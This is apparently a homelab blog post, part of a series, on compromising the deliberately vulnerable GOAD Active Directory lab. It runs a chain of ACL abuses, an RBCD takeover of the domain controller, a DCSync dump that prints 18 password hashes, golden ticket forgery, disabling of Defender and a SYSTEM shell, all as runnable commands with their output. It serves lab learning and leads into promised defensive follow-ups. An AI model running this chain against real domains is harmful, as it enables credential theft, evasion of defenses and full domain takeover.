---
title: Owning the Root Domain in Active Directory (GOAD Part 4)
categories:
  - homelab
tags:
  - active-directory
  - red-team
  - goad
  - homelab
---
## Summary

In the previous post, I recovered credentials for a high-value account, `tywin.lannister`. This post shows how I turned that one account into full control of the domain by abusing a chain of misconfigured Active Directory permissions (ACLs), each compromised account handing me the rights to the next, until I reached the domain controller itself. **From there I ran a DCSync attack to dump every password hash in the domain (all 18 accounts) and forged a golden ticket for persistent domain access.**

The chain ran 8 steps, abusing these AD rights along the way:
- `ForceChangePassword`
- `GenericWrite`
- `WriteDacl`
- `AddSelf`
- `AddMember`
- `WriteOwner`
- `GenericAll`

To outline, in this post I:
1. Walk the permission-abuse chain from `tywin.lannister` up to the domain controller
2. Seize the DC using resource-based constrained delegation (RBCD)
3. DCSync every hash, then forge a golden ticket for persistence

## Walking the ACL Abuse Chain

### 1. `ForceChangePassword`: tywin -> jaime

With `tywin.lannister` compromised, I started by reviewing the outbound control he had over other objects in the domain.

`tywin.lannister` can reset `jaime.lannister`'s password without knowing the current one.

![BloodHound: tywin.lannister has ForceChangePassword over jaime.lannister](/assets/images/goad/bloodhound-tywin-forcechangepassword-jaime.png)


`BloodHound`'s tooltip suggests a command for abusing each edge. For this one, I reset jaime's password from Linux:

```bash
$ net rpc password "jaime.lannister" "Fak3P@ssword" -U "sevenkingdoms.local"/"tywin.lannister"%"powerkingftw135" -S "192.168.56.10"
```


### 2. `GenericWrite`: jaime -> joffrey (targeted Kerberoasting)

With jaime compromised, BloodHound showed her next edge:

![BloodHound: jaime.lannister has GenericWrite over joffrey.baratheon](/assets/images/goad/bloodhound-jaime-genericwrite-joffrey.png)


`GenericWrite` lets me modify attributes on the target account. I used it to write a Service Principal Name (SPN) onto `joffrey.baratheon`, which makes him Kerberoastable: once an account has an SPN, any user can request a service ticket for it, and that ticket comes back encrypted with the account's password hash to crack offline. The `targetedKerberoast` script adds the SPN, requests the ticket, and removes the SPN again in one pass:

```bash
$ ./targetedKerberoast.py -v -d sevenkingdoms.local -u jaime.lannister -p 'Fak3P@ssword' --dc-ip 192.168.56.10
```

```text
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[VERBOSE] SPN added successfully for (joffrey.baratheon)
[+] Printing hash for (joffrey.baratheon)
$krb5tgs$23$*joffrey.baratheon$SEVENKINGDOMS.LOCAL$sevenkingdoms.local/joffrey.baratheon*$564488abe83d78207b52a2143e46a6ed7f5f325fb043c04673a862ee98ca440e580390e87989ff7f9aba57a9b3a889ec49e04025d4aa82147b74a70cdebe18a153aaaf37...
[VERBOSE] SPN removed successfully for (joffrey.baratheon)
```

Cracking the hash with hashcat (mode `13100`) revealed joffrey's password: `1killerlion`.

### 3. `WriteDacl`: joffrey -> tyron

`joffrey.baratheon` can modify the permissions (DACL) on `tyron.lannister`.

![BloodHound: joffrey.baratheon has WriteDacl over tyron.lannister](/assets/images/goad/bloodhound-joffrey-writedacl-tyron.png)

`WriteDacl` lets me rewrite an object's access list. I used it to grant joffrey full control over tyron, then reset tyron's password with that new control. First, the DACL edit:

```bash
$ impacket-dacledit -action 'write' -rights 'FullControl' -principal 'joffrey.baratheon' -target 'tyron.lannister' 'sevenkingdoms.local'/'joffrey.baratheon':'1killerlion'
```

```text
[*] DACL backed up to dacledit-20261216-165609.bak
[*] DACL modified successfully!
```

---

Then the password reset:

```bash
$ net rpc password "tyron.lannister" "Fak3P@ssword" -U "sevenkingdoms.local"/"joffrey.baratheon"%"1killerlion" -S "192.168.56.10"
```

Verify the password works with `nxc`:

```console
$ nxc smb 192.168.56.10 -u tyron.lannister -p "Fak3P@ssword"
```

```
SMB  192.168.56.10  445  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING)
SMB  192.168.56.10  445  KINGSLANDING  [+] sevenkingdoms.local\tyron.lannister:Fak3P@ssword
```

The login succeeds, so tyron is mine.

### 4. `AddSelf`: tyron -> Small Council

`AddSelf` lets tyron add himself to the `Small Council` group:

![BloodHound: tyron.lannister has AddSelf over the Small Council group](/assets/images/goad/bloodhound-tyron-addself-small-council.png)

```bash
$ bloodyAD --host 192.168.56.10 -d sevenkingdoms.local -u tyron.lannister -p 'Fak3P@ssword' add groupMember "Small Council" tyron.lannister
```

To verify tyron is in the group:

```bash
$ net rpc group members "Small Council" -U 'sevenkingdoms.local/tyron.lannister%Fak3P@ssword' -S 192.168.56.10
```

```console
--snip--
...
SEVENKINGDOMS\tyron.lannister
...
SEVENKINGDOMS\maester.pycelle
--snip--
```

tyron is now a member of the Small Council.

### 5. `AddMember`: Small Council -> DragonStone

Membership in the Small Council carries the right to add members to the `DragonStone` group.

![BloodHound: the Small Council group has AddMember over the DragonStone group](/assets/images/goad/bloodhound-small-council-addmember-dragonstone.png)


```bash
$ net rpc group addmem "DragonStone" "tyron.lannister" -U "sevenkingdoms.local"/"tyron.lannister"%"Fak3P@ssword" -S "192.168.56.10"
```

Verify tyron is in DragonStone:

```bash
$ net rpc group members "DragonStone" -U 'sevenkingdoms.local/tyron.lannister%Fak3P@ssword' -S 192.168.56.10
```

```console
SEVENKINGDOMS\tyron.lannister
```


### 6. `WriteOwner`: DragonStone -> Kingsguard

`DragonStone` holds `WriteOwner` over the `Kingsguard` group.

![BloodHound: the DragonStone group has WriteOwner over the Kingsguard group](/assets/images/goad/bloodhound-dragonstone-writeowner-kingsguard.png)

`WriteOwner` is a three-step abuse: become the owner, grant myself a useful permission, then add myself to the group.

First, take ownership:
```bash
$ impacket-owneredit -action write -new-owner 'tyron.lannister' -target 'KINGSGUARD' 'sevenkingdoms.local'/'tyron.lannister':'Fak3P@ssword' -dc-ip '192.168.56.10'
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Current owner information below
[*] - SID: S-1-5-21-158506862-4270856789-2850283384-1000
[*] - sAMAccountName: vagrant
[*] - distinguishedName: CN=vagrant,CN=Users,DC=sevenkingdoms,DC=local
[*] OwnerSid modified successfully!
```

---

Second, grant myself write access to the group's membership:
```bash
$ impacket-dacledit -action 'write' -rights 'WriteMembers' -principal 'tyron.lannister' -target-dn 'CN=KINGSGUARD,OU=CROWNLANDS,DC=SEVENKINGDOMS,DC=LOCAL' 'sevenkingdoms.local'/'tyron.lannister':'Fak3P@ssword'
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

/usr/share/doc/python3-impacket/examples/dacledit.py instead.
  with codecs.open(self.filename, 'w', 'utf-8') as
[*] DACL backed up to dacledit-20261218-220147.bak
[*] DACL modified successfully!
```

---

Third, add myself to the group, the same way as before:
```bash
$ bloodyAD --host 192.168.56.10 -d sevenkingdoms.local -u tyron.lannister -p 'Fak3P@ssword' add groupMember "Kingsguard" tyron.lannister
```

```text
[+] tyron.lannister added to Kingsguard
```


### 7. `GenericAll`: Kingsguard -> stannis

Membership in `Kingsguard` grants `GenericAll` (full control) over `stannis.baratheon`, so I reset his password.

![BloodHound: the Kingsguard group has GenericAll over stannis.baratheon](/assets/images/goad/bloodhound-kingsguard-genericall-stannis.png)

```bash
$ net rpc password "stannis.baratheon" "Fak3P@ssword" -U "sevenkingdoms.local"/"tyron.lannister"%"Fak3P@ssword" -S "192.168.56.10"
```

## Seizing the Domain Controller with RBCD

The eighth and final link is the valuable one: `stannis.baratheon` has `GenericAll` over the `KINGSLANDING` computer object, the domain controller itself.

![BloodHound: stannis.baratheon has GenericAll over the KINGSLANDING computer and is MemberOf the Small Council](/assets/images/goad/bloodhound-stannis-genericall-dc.png)


Full control over the DC's computer object lets me abuse resource-based constrained delegation (RBCD): I create a computer account I control, tell the DC to trust it to act on behalf of other users, then request a Kerberos ticket impersonating `Administrator` to the DC. Three steps.


First, create an attacker-controlled computer account:

```bash
$ impacket-addcomputer -method LDAPS -computer-name "KALI-ATTACKER$" -computer-pass "Fak3P@ssword" -dc-ip 192.168.56.10 'sevenkingdoms.local/stannis.baratheon:Fak3P@ssword'
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Successfully added machine account KALI-ATTACKER$ with password Fak3P@ssword.
```

---

Second, configure the DC to allow my computer account to delegate to it:

```bash
$ impacket-rbcd -delegate-from 'KALI-ATTACKER$' -delegate-to "KINGSLANDING$" -action write -dc-ip 192.168.56.10 'sevenkingdoms.local/stannis.baratheon:Fak3P@ssword'
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] KALI-ATTACKER$ can now impersonate users on KINGSLANDING$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     KALI-ATTACKER$   (S-1-5-21-158506862-4270856789-2850283384-1123)
```


---

Third, request a service ticket impersonating `Administrator` for the DC's host service:

```bash
$ impacket-getST -spn 'host/kingslanding.sevenkingdoms.local' -impersonate 'Administrator' -dc-ip 192.168.56.10 'sevenkingdoms.local/KALI-ATTACKER$:Fak3P@ssword'
```



## DCSync: Dumping Every Hash

With the Administrator ticket, I could authenticate to the DC as Administrator. First I exported the ticket so `impacket` tools would use it:

```bash
$ export KRB5CCNAME='Administrator@host_kingslanding.sevenkingdoms.local@SEVENKINGDOMS.LOCAL.ccache'
```

Then I used it to pull the DC's own machine account hash:

```bash
$ impacket-secretsdump -k -no-pass -use-vss -dc-ip 192.168.56.10 'sevenkingdoms.local/Administrator@kingslanding.sevenkingdoms.local'
```

The output is dense, but the value I need is the NTLM hash for the `KINGSLANDING$` machine account (the last line):

```text
SEVENKINGDOMS\KINGSLANDING$:aes256-cts-hmac-sha1-96:1335cb0e6887fbcd9abf1938a27e4bb49a87e90e6398...
SEVENKINGDOMS\KINGSLANDING$:aes128-cts-hmac-sha1-96:ccc0f4c9f1b93bf5c027b41af594f86c
SEVENKINGDOMS\KINGSLANDING$:des-cbc-md5:bce54f7c8562a1f1
SEVENKINGDOMS\KINGSLANDING$:plain_password_hex:9d4223c081cde9fc7945dac6697cb6f8a46ae6afd4c3f4c0...
SEVENKINGDOMS\KINGSLANDING$:aad3b435b51404eeaad3b435b51404ee:bb1a6d0a8f85beef6150ada401bc9e00:::
```

A domain controller's own machine account has the right to replicate directory data, which is exactly what DCSync abuses. So I used the `KINGSLANDING$` hash to dump every credential in the domain:

```bash
$ nxc smb 192.168.56.10 -u 'KINGSLANDING$' -H 'bb1a6d0a8f85beef6150ada401bc9e00' --ntds
```

```console
SMB  192.168.56.10  445  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local)
SMB  192.168.56.10  445  KINGSLANDING  [+] sevenkingdoms.local\KINGSLANDING$:bb1a6d0a8f85beef6150ada401bc9e00
SMB  192.168.56.10  445  KINGSLANDING  [-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
SMB  192.168.56.10  445  KINGSLANDING  [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB  192.168.56.10  445  KINGSLANDING  Administrator:500:aad3b435b51404eeaad3b435b51404ee:c66d72021a2d4744409969a581a1705e:::
SMB  192.168.56.10  445  KINGSLANDING  Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB  192.168.56.10  445  KINGSLANDING  krbtgt:502:aad3b435b51404eeaad3b435b51404ee:f9fa80ad525c35c7226c5ee7d8816a56:::
SMB  192.168.56.10  445  KINGSLANDING  vagrant:1000:aad3b435b51404eeaad3b435b51404ee:e02bc503339d51f71d913c245d35b50b:::
SMB  192.168.56.10  445  KINGSLANDING  tywin.lannister:1112:aad3b435b51404eeaad3b435b51404ee:af52e9ec3471788111a6308abff2e9b7:::
SMB  192.168.56.10  445  KINGSLANDING  jaime.lannister:1113:aad3b435b51404eeaad3b435b51404ee:d0e8363acc03f27e412bed3727e5f188:::
SMB  192.168.56.10  445  KINGSLANDING  cersei.lannister:1114:aad3b435b51404eeaad3b435b51404ee:c247f62516b53893c7addcf8c349954b:::
SMB  192.168.56.10  445  KINGSLANDING  tyron.lannister:1115:aad3b435b51404eeaad3b435b51404ee:d0e8363acc03f27e412bed3727e5f188:::
SMB  192.168.56.10  445  KINGSLANDING  robert.baratheon:1116:aad3b435b51404eeaad3b435b51404ee:9029cf007326107eb1c519c8ea60dbe:::
SMB  192.168.56.10  445  KINGSLANDING  joffrey.baratheon:1117:aad3b435b51404eeaad3b435b51404ee:3b60abbc25770511334b3829866b08f1:::
SMB  192.168.56.10  445  KINGSLANDING  renly.baratheon:1118:aad3b435b51404eeaad3b435b51404ee:1e9ed4fc99088768eed631acfcd49bce:::
SMB  192.168.56.10  445  KINGSLANDING  stannis.baratheon:1119:aad3b435b51404eeaad3b435b51404ee:d0e8363acc03f27e412bed3727e5f188:::
SMB  192.168.56.10  445  KINGSLANDING  petyer.baelish:1120:aad3b435b51404eeaad3b435b51404ee:6c439acfa121a821552568b086c8d210:::
SMB  192.168.56.10  445  KINGSLANDING  lord.varys:1121:aad3b435b51404eeaad3b435b51404ee:52ff2a79823d81d6a3f4f8261d7acc59:::
SMB  192.168.56.10  445  KINGSLANDING  maester.pycelle:1122:aad3b435b51404eeaad3b435b51404ee:9a2a96fa3ba6564e755e8d455c007952:::
SMB  192.168.56.10  445  KINGSLANDING  KINGSLANDING$:1001:aad3b435b51404eeaad3b435b51404ee:bb1a6d0a8f85beef6150ada401bc9e00:::
SMB  192.168.56.10  445  KINGSLANDING  KALI-ATTACKER$:1123:aad3b435b51404eeaad3b435b51404ee:d0e8363acc03f27e412bed3727e5f188:::
SMB  192.168.56.10  445  KINGSLANDING  NORTH$:1104:aad3b435b51404eeaad3b435b51404ee:5ebeba938a3ea780460349d6a39cd29e:::
SMB  192.168.56.10  445  KINGSLANDING  [+] Dumped 18 NTDS hashes to /home/kali/.nxc/logs/ntds/KINGSLANDING_192.168.56.10_2026-12-19...
```

That's game over. The dump holds every credential in the domain, including `Administrator` (RID 500) and, critically, `krbtgt` (RID 502), 18 accounts in all. With the Administrator hash I have immediate access, and with the `krbtgt` hash I can forge tickets at will.


## Persistence: Forging a Golden Ticket

At this point I can do anything in the domain: install rootkits, tamper with logs, and so on. To demonstrate durable access, I forged a golden ticket as the final step.

A golden ticket is a Kerberos ticket-granting ticket signed with the `krbtgt` account's hash. Because every ticket in the domain is ultimately validated against `krbtgt`, a ticket forged with that hash is trusted completely, and `krbtgt` is almost never rotated, so it survives password resets of individual accounts. It needs three ingredients:
1. the `krbtgt` hash (from the DCSync dump)
2. the domain SID
3. the domain FQDN

I only needed the SID, so I grabbed it:

```bash
$ impacket-lookupsid 'sevenkingdoms.local/KINGSLANDING$@192.168.56.10' -hashes ':bb1a6d0a8f85beef6150ada401bc9e00'
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Brute forcing SIDs at 192.168.56.10
[*] StringBinding ncacn_np:192.168.56.10[\pipe\lsarpc]
[*] Domain SID is: S-1-5-21-158506862-4270856789-2850283384
```

---

Then I forged the ticket, using the `krbtgt` hash (`f9fa80ad...`) from the dump:

```bash
$ impacket-ticketer -nthash "f9fa80ad525c35c7226c5ee7d8816a56" -domain-sid S-1-5-21-158506862-4270856789-2850283384 -domain sevenkingdoms.local Administrator
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for sevenkingdoms.local/Administrator
[*]     PAC_LOGON_INFO
[*]     PAC_CLIENT_INFO_TYPE
[*]     EncTicketPart
[*]     EncAsRepPart
[*] Signing/Encrypting final ticket
[*]     EncTicketPart
[*]     EncASRepPart
[*] Saving/Updating ticket in Administrator.ccache
```

Then I exported the ticket so later `impacket` commands would use it:

```bash
$ export KRB5CCNAME=Administrator.ccache
```

## Proof of Control: SYSTEM on the DC

To prove code execution, I used the credentials from the dump. Windows Defender was interfering, so I first connected over WinRM with the Administrator hash (a pass-the-hash login) and disabled real-time protection:

```console
$ evil-winrm -i 192.168.56.10 -u Administrator -H c66d72021a2d4744409969a581a1705e
Evil-WinRM shell v4.1
Info: Establishing connection to remote endpoint
Info: Connection successful
```

```powershell
*Evil-WinRM* PS C:\Users\administrator\Documents> whoami
sevenkingdoms\administrator
```

```powershell
*Evil-WinRM* PS C:\> Set-MpPreference -DisableRealtimeMonitoring $true
*Evil-WinRM* PS C:\> Set-MpPreference -SubmitSamplesConsent NeverSend
*Evil-WinRM* PS C:\> Set-MpPreference -MAPSReporting Disable
```

---

Then I used the forged ticket (a pass-the-ticket login) to get a SYSTEM shell on the DC via `psexec`:

```console
$ impacket-psexec -k -no-pass 'sevenkingdoms.local/Administrator@kingslanding.sevenkingdoms.local'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Requesting shares on kingslanding.sevenkingdoms.local.....
[*] Found writable share ADMIN$
[*] Uploading file djkfDYgj.exe
[*] Opening SVCManager on kingslanding.sevenkingdoms.local.....
[*] Creating service dJXr on kingslanding.sevenkingdoms.local.....
[*] Starting service dJXr.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.1935]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32> whoami
nt authority\system
```

`nt authority\system` on the domain controller: full control of `sevenkingdoms.local`, reached from a single low-privilege foothold by chaining misconfigured permissions.


## Conclusion

This series documents one complete path from a single low-privilege foothold to full control of the GOAD domain. It's a proof of concept, not the only route: GOAD can be rooted several ways, and this is just one of them.

From here, I'll return to this same lab from the defender's side across two follow-up series:

- **Threat hunting:** detecting the attacks from this series with Wazuh, and building the alerts that would have caught each step.
- **Vulnerability management:** remediating and patching the misconfigurations I abused, then re-running the attacks to confirm the fixes actually hold.

Same lab, two perspectives: first the attack, then the defense.
